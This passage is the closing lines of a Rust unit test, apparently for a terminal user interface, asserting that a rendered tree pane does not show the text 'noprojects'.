        let pane = tree_pane(&draw(&f.state, 120, 30));
        assert!(!pane.contains("noprojects"), "{pane}");
    }
}
